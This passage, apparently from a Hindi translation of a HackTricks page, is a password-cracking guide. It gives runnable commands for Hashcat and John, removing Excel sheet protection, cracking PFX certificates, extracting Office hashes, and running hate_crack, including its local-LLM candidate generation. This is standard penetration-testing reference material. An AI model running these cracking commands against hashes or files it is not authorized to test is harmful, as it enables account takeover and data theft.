अगर आपके पास पासवर्ड से सुरक्षित कॉलम वाली xlsx फ़ाइल है, तो आप उसे असुरक्षित कर सकते हैं:

- **इसे google drive पर अपलोड करें** और पासवर्ड अपने आप हटा दिया जाएगा
- इसे **मैन्युअल रूप से हटाने** के लिए:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### PFX प्रमाणपत्र

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## Tools

**Hash के उदाहरण:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### शब्द-सूचियाँ

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Wordlist जनरेशन टूल्स**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** कॉन्फ़िगर किए जा सकने वाले base chars, keymap और routes वाला उन्नत keyboard-walk generator।

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

_**/etc/john/john.conf**_ पढ़ें और इसे configure करें

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat attacks

- **Wordlist attack** (`-a 0`) rules के साथ

**Hashcat** में पहले से ही **rules वाला एक फ़ोल्डर** शामिल है, लेकिन आप [**यहाँ अन्य दिलचस्प rules पा सकते हैं**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Rule files की व्याख्या और प्रोफाइलिंग

Hashcat rules opcode को बाएँ से दाएँ execute करते हैं। जब operations position zero पर काम करते हैं, तो इन्हें गलत समझना आसान है: `^e ^h ^t` पहले `e`, फिर `h`, और फिर `t` जोड़ता है, इसलिए `password` बदलकर `thepassword` हो जाता है। Substitutions, case-sensitive byte comparisons होते हैं, इसलिए `sa@` जैसा rule uppercase `A` के लिए कुछ नहीं करता। अपरिचित rules पर GPU time लगाने से पहले, उन्हें representative lowercase, uppercase और mixed-case basewords के साथ test करें।<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) हर intermediate candidate दिखा सकता है और पूरी rule file में opcode distribution का सारांश दे सकता है। Static opcode counts से पता चलता है कि कोई file मुख्य रूप से characters जोड़ती है, शुरुआत में लगाती है, बदलती है या काटती है। इनसे यह साबित नहीं होता कि कोई rule password crack करेगा, लेकिन ये target population के देखे गए password patterns से मेल खाने वाला rule set चुनने में मदद करते हैं।<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### debug logs के साथ redundant rules कम करें

Hashcat debug mode, rule transformations को सामान्य status और result output से अलग रिकॉर्ड करता है। Mode `4` में `baseword:rule:candidate` लिखा जाता है; mode `5` में source wordlist भी जोड़ी जाती है। हमेशा `--debug-file` स्पष्ट रूप से सेट करें। अन्यथा Hashcat अपनी profile directory में `hashcat.debugfile` खोलता है, और stdout को redirect करने पर इन records के बजाय console stream capture होती है। Debug files append mode में खोली जाती हैं, इसलिए नया measurement शुरू करने से पहले पुरानी file हटाएँ या rotate करें, और इसे सुरक्षित रखें क्योंकि इसमें plaintext basewords और candidates होते हैं।<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

`frequency` का उपयोग सबसे अधिक लागू होने वाले rules खोजने के लिए, `basewords` का उपयोग अलग-अलग input की coverage मापने के लिए, और `candidates` का उपयोग अलग-अलग outputs गिनने के लिए करें। Candidate ranking आमतौर पर trimming शुरू करने का सबसे अच्छा तरीका है, क्योंकि कोई rule अक्सर लागू होने के बावजूद कई inputs को duplicate candidates में समेट सकता है। सबसे अधिक उपयोगी rules को एक छोटी file में copy करें, उसे बाकी hashes पर फिर से चलाएँ, और दोनों runs की reports की तुलना करें। Mode `5` यह भी दिखाता है कि हर source wordlist से उपयोगी basewords मिलते हैं या नहीं; जब data में colons होने के कारण automatic detection अस्पष्ट हो, तो parsing ज़बरदस्ती करने के लिए `--debug-mode 4` या `--debug-mode 5` का उपयोग करें।<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator** attack

hashcat से **2 wordlists को 1 में combine करना** संभव है।\
अगर list 1 में **"hello"** शब्द हो और दूसरी में **"world"** और **"earth"** शब्दों वाली 2 lines हों, तो `helloworld` और `helloearth` शब्द generate होंगे।

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Grammar-driven combinator attacks (encrypted Office उदाहरण)

कोई password लंबा हो सकता है और उसमें कई character classes हो सकती हैं, फिर भी किसी ज्ञात grammar का पालन करने पर उसका **प्रभावी search space** छोटा हो सकता है। अधिकृत assessment के दौरान प्राप्त encrypted Office दस्तावेज़ के लिए, `office2john.py` password-verification record निकालता है; इससे online lockouts, throttling या MFA के बिना स्थानीय रूप से अनुमान लगाने की सुविधा मिलती है। यह दस्तावेज़ के encryption को bypass नहीं करता।<sup>[[2]](#references)[[5]](#references)</sup>

John द्वारा जोड़े गए filename field को हटाएँ, ताकि Hashcat को केवल verifier मिले:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

निकाले गए prefix से `-m` चुनें, file extension से नहीं। Hashcat `$office$*2007*`, `$office$*2010*`, और `$office$*2013*` को modes `9400`, `9500`, और `9600` से मैप करता है; पुराने `$oldoffice$0/$1` और `$oldoffice$3/$4` records क्रमशः modes `9700` और `9800` का उपयोग करते हैं।<sup>[[3]](#references)</sup>

अगर password reuse, policies, hints या user को जानने वाले लोगों से मिली जानकारी से `<word><number><optional !><word>` जैसा grammar पता चलता है, तो स्वतंत्र रूप से enumerate किए जा सकने वाले prefix को left dictionary के रूप में तैयार करें। इस उदाहरण में `0` से `99` तक की संख्याएँ जाँची जाती हैं; range और transformations को assessment से मिले साक्ष्यों के अनुसार बदलें।<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat attack mode `1` right dictionary की हर line को left dictionary की हर line के अंत में जोड़ता है, इसलिए `L` और `R` lines वाली files से लागू किए गए किसी भी rule से पहले `L × R` candidates बनते हैं। नीचे दिया गया command विशेष रूप से legacy `$oldoffice$3/$4` record के लिए है; अन्य Office formats के लिए mode बदलें।<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

यह preprocessing pattern अन्य offline-verifiable formats पर भी लागू होता है: पूरे nominal length को brute-force करने के बजाय, किसी एक component के लिए केवल संभावित capitalization, dates, separators, digits या punctuation enumerate करें, फिर उसे बाकी component के साथ combine करें।<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Run शुरू करने से पहले `.hcmask` फ़ाइलों को validate करें

किसी malformed line का पता valid masks के बीच नहीं चल पाता, इसलिए attack शुरू करने से पहले पूरी फ़ाइल और उसके अनुमानित keyspace को validate करें। HashcatRosetta विफल line की जानकारी देता है और कोई भी mask invalid होने पर non-zero status लौटाता है, जिससे यह जाँच scripts या CI के लिए उपयुक्त है।<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Mask files को generic CSV या text parsers से normalize न करें। Hashcat custom charsets `?1` से `?8` तक सपोर्ट करता है, `#` को comment केवल तभी मानता है जब वह पहला byte हो, और `?` tokens को interpret करने से पहले backslash escapes को एक pass में हटा देता है। इसलिए `#` से पहले का leading whitespace mask data होता है, और escaping से यह बदल सकता है कि कोई sequence literal है या charset token।<sup>[[6]](#references)[[9]](#references)</sup>

- Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`) attack

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### hate_crack के साथ लक्ष्य-प्रशिक्षित Hashcat पास

[hate_crack](https://github.com/trustedsec/hate_crack) आपके पास hash file होने और उसका Hashcat mode पता होने के बाद स्थानीय Hashcat पास को व्यवस्थित करता है। Hashcat को अलग से इंस्टॉल करना होगा। submodules के साथ clone करें, `make` चलाएँ, फिर एक interactive session शुरू करें; उदाहरण mode `1000` NTLM है, सार्वभौमिक डिफ़ॉल्ट नहीं। PCFG और PRINCE-LING विकल्पों का उपयोग करने से पहले मौजूदा clones में `git submodule update --init --recursive` चलाना होगा।<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**रिकवर किए गए plaintexts से grammar सीखें।** पहले dictionary/rule pass चलाएँ, फिर target-relevant plaintexts पर `pcfg_cracker` को train करें। `config.json` में `pcfgRuleset` को trained ruleset पर सेट करें और संभावित structures को Hashcat में stream करने के लिए PCFG (menu `20`) चुनें, या grammar-guided PRINCE base list बनाने के लिए PRINCE-LING (`21`) चुनें। `pcfgMaxCandidates` और `pcfgPrinceLingMaxCandidates` से दोनों generators को सीमित करें; hate_crack आपके लिए grammar train नहीं करता। PCFG baseword के बाद digits और symbols जैसे structures की probability सीखता है, जबकि [combinator example](#grammar-driven-combinator-attacks-encrypted-office-example) में grammar fixed होती है।<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**ज्ञात passwords से rules को उल्टा निकालें।** Spoonman (menu `22`) एक plaintext corpus लेता है, जिसमें मौजूदा session की nonempty `.out` file भी शामिल है, और देखे गए passwords को फिर से बनाने वाले lowercase letter basewords तथा Hashcat rules निकालता है। यह rules को उन corpus passwords की संख्या के आधार पर rank करता है जिन्हें वे reproduce करते हैं। top-50%-coverage tier से शुरू करें और keyspace में बढ़ोतरी को उचित ठहराया जा सके तभी आगे विस्तार करें; जब coverage mutation के बजाय missing stem से सीमित हो, तो निकाले गए basewords को अन्य प्रासंगिक wordlists के साथ मिलाएँ। Hashcat प्रति rule अधिकतम 31 functions स्वीकार करता है और इसका position alphabet केवल `0`–`35` indices तक सीमित है; जब किसी password को encode नहीं किया जा सकता, तो Spoonman literal baseword और no-op rule का उपयोग करता है। बहुत बड़े corpora इसकी bounded-memory counter cap तक पहुँच सकते हैं, इसलिए पूर्ण reconstruction मान लेने के बजाय रिपोर्ट की गई coverage देखें। Output को स्वतंत्र रूप से फिर से इस्तेमाल करने से पहले [Hashcat rule behavior](#explain-and-profile-rule-files) देखें।<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**उपलब्ध evidence के अनुसार generator चुनें।** OMEN (`13`) password list से character-transition model train करता है और probability order में candidates की सूची बनाता है, जिसकी सीमा `omenMaxCandidates` है। इसके बजाय Markov brute force (`15`) मौजूदा `.out` cracks या चुनी हुई list से `.hcstat2` table बना सकता है और incremental length range जाँच सकता है। जब target intelligence passwords के बजाय prose हो, तो N-gram (`16`) `ngramX.bin` को corpus देता है, जिसमें gzip input भी शामिल है; इसका default group size तीन है। ये अलग-अलग विकल्प हैं, एक ही candidate list की तीन प्रतियाँ नहीं।<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**केवल छोटे, संभावित pools का विस्तार करें।** Permutation (`17`) प्रत्येक input word के सभी characters का क्रम बदलता है, इसलिए एक आठ-character word भी `8!` orderings देता है। Combipow (`19`) छोटे passphrase word pool से nonempty subset combinations निकालता है; `-s` spaces जोड़ता है और tool 63 से अधिक input lines स्वीकार नहीं करता। Combinator (`6`) `--sepFill` के जरिए कई wordlists को separators के साथ जोड़ सकता है; सामान्य two-list concatenation ऊपर दिए गए [native Hashcat combinator](#hashcat-attacks) में शामिल है।<sup>[[13]](#references)[[14]](#references)</sup>

**Feedback attacks का बजट तय करें।** Fingerprint (`5`) हर round में पूरे corpus को फिर से expand करने के बजाय, बढ़ती fragment lengths के साथ नए cracked passwords को iteratively expand करता है; इसका combination keyspace threshold बहुत बड़ा `-a 1` pass छोड़ देता है। Hybrid (`7`) व्यापक `?a` prepend/append masks से पहले कम खर्चीले `?s?d` decorations आज़माता है; `hcatHybridMaxRuntime` run की अवधि सीमित करता है। यह इसलिए महत्वपूर्ण है क्योंकि hybrid pass की लागत wordlist size और mask space के गुणनफल के बराबर होती है, इसलिए बड़ी list पर व्यापक mask शुरुआती passes से कहीं अधिक महँगा हो सकता है।<sup>[[13]](#references)[[14]](#references)</sup>

**Recovered passwords से local LLM की मदद से candidates बनाएँ।** शुरुआती pass से nonempty `<hashfile>.out` मिलने के बाद, hate_crack का LLM attack (main menu `12`, **Cracked passwords** submenu `3`) target-specific basewords, years, suffixes और casing का अनुमान लगा सकता है, फिर नए candidates Hashcat को भेज सकता है। छोटे corpora में model prompt के भीतर recovered plaintexts शामिल किए जा सकते हैं; बड़े corpora के लिए इसके बजाय statistics का सारांश बनाया जाता है। यह केवल ऊपर दिए गए तयशुदा [rules](#explain-and-profile-rule-files) या [masks](#hashcat-attacks) को दोहराने के बजाय देखे गए conventions को generalize करता है।<sup>[[13]](#references)[[14]](#references)</sup>

hate_crack की `.env` file में पहले से serve किए जा रहे local Ollama model को configure करें; यह model को अपने-आप pull नहीं करता। `OLLAMA_NO_CLOUD=true` cloud-tagged models और offsite endpoint addresses को अस्वीकार करता है। केवल localhost endpoint होना पर्याप्त नहीं है: Ollama किसी `-cloud` model को remote रूप से proxy कर सकता है, और prompts में recovered plaintexts या corpus statistics हो सकते हैं। यह setting private-network endpoints की अनुमति देती है और transport proxy की संभावना को खारिज नहीं कर सकती, इसलिए client data भेजने से पहले inference path की पुष्टि करें।<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

सस्ता rule, mask और target-trained passes आज़माकर मिलने वाले संभावित passwords की संख्या की तुलना करें, फिर बड़ा budget आवंटित करें। मॉडल अनुमान बनाता है; Hashcat फिर उन्हें hashes के विरुद्ध जाँचता है।<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat मोड

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking Linux Hashes - /etc/shadow फ़ाइल

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows Hashes को Cracking करना

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

सामान्य एप्लिकेशन हैश को क्रैक करना

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [GoBruteforcer के अंदर: AI-generated server defaults, कमजोर passwords और crypto-केंद्रित campaigns](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat के उदाहरण hashes और Microsoft Office modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat combinator attack](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Credentials की estate planning](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta repository](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat debug-file implementation](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat command-line help](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Password Cracking के Rosetta Stone को समझना](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker repository और उपयोग](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN repository और user guide](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman का मूल issue और rule derivation design](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack repository और attack documentation](https://github.com/trustedsec/hate_crack)
- [14] [2.0 के बाद hate_crack में नया क्या है](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM destination policy](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack का उपयोग](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack known-plaintext tutorial](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
